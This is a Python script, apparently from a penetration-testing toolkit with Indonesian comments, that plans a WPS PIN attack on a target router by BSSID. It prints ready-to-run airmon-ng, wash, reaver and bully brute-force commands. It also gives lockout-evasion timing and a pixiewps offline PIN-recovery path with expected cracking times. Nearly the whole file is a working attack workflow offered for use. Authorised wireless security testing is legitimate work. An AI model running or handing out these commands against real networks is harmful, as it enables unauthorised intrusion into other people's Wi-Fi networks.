#!/usr/bin/env python3
"""offensive-wps - WPS attack planner and PIN workflow.

Builds the reaver/bully run for a BSSID, explains the lockout behaviour that
decides whether the attack is hours or days, and prints the pixiewps path when
the router is vulnerable to the offline PIN derivation.
"""
import argparse
import os
import sys

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log


def plan(iface, bssid, channel):
    return [
        f"sudo airmon-ng start {iface}",
        f"sudo wash -i {iface}mon -C          # cari 'WPS Locked: No'",
        f"sudo reaver -i {iface}mon -b {bssid} -c {channel} -vv -K 1 "
        f"-d 2 -T 1 -N",
        f"sudo bully {iface}mon -b {bssid} -c {channel} -d -v 3",
        "# lockout: kalau AP mengunci setelah 10 percobaan, jeda 60s atau "
        "pindah ke pixiewps",
    ]


PIXIE = """# pixiewps: hanya kalau AP memakai chipset rentan (RTL88xx, MediaTek lama)
sudo reaver -i wlan0mon -b {bssid} -K 1 -vv     # simpan PKE, PKR, E-Hash1/2
sudo pixiewps -e <pke> -r <pkr> -s <e-hash1> -z <e-hash2> \\
              -a <authkey> -n <e-nonce> -m <r-nonce>
"""


def run(a):
    log.banner("wps")
    if not a.bssid:
        log.err("butuh --bssid")
        return 1
    log.info(f"target {a.bssid} ch={a.channel}")
    for line in plan(a.iface, a.bssid, a.channel):
        if line.startswith("#"):
            log.info(line[2:])
            continue
        log.raw("    " + line)

    print()
    log.info("jalur offline (jauh lebih cepat, kalau rentan):")
    print(PIXIE.format(bssid=a.bssid))

    print()
    log.ok("ekspektasi waktu: online PIN 4-10 jam (lockout), pixiewps < 1 menit")
    log.warn("WPS sering dimatikan di firmware baru; wash akan menunjukkan "
             "'WPS Locked: Yes'")
    if a.evidence:
        log.evidence(a.evidence, "wps.jsonl", {"bssid": a.bssid})
    return 0


def add_args(p):
    p.add_argument("--bssid", required=True)
    p.add_argument("--iface", default="wlan0")
    p.add_argument("--channel", default="6")
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_wps", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
